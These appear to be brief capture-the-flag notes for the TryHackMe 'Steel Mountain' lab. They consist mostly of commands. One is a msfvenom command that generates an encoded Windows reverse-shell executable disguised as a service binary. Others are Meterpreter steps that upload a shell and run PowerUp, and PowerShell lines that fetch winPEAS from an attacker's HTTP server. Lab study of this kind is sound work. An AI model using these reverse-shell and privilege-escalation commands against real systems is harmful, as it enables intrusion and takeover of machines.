# With Metasploit

* https://blog.razrsec.uk/steel-mountain-walkthrough/
* https://medium.com/@ratiros01/tryhackme-steel-mountain-2ab2353cb302

```
upload shell_path/shell_name
load powershell
powershell_shell
. .\PowerUp.ps1
Invoke-AllChecks
```

`msfvenom -p windows/shell_reverse_tcp LHOST=10.10.22.145 LPORT=4443 -e x86/shikata_ga_nai -f exe -o ASCService.exe`



# Without Metasploit
Using SimpleHTTPServer, netcat and the payload to get the shell.
Use powershell and winPEAS to escalation.

```
powershell -c "Invoke-WebRequest -Uri http://10.4.3.98:8910/winPEAS.exe" -OutFile winPEAS.exe 
powershell -c "Invoke-WebRequest -OutFile winPEAS.exe http://10.4.3.98:8910/winPEAS.exe"
powershell -c wget "http://10.4.3.98/winPEAS.exe" -outfile "winPEAS.exe"
```
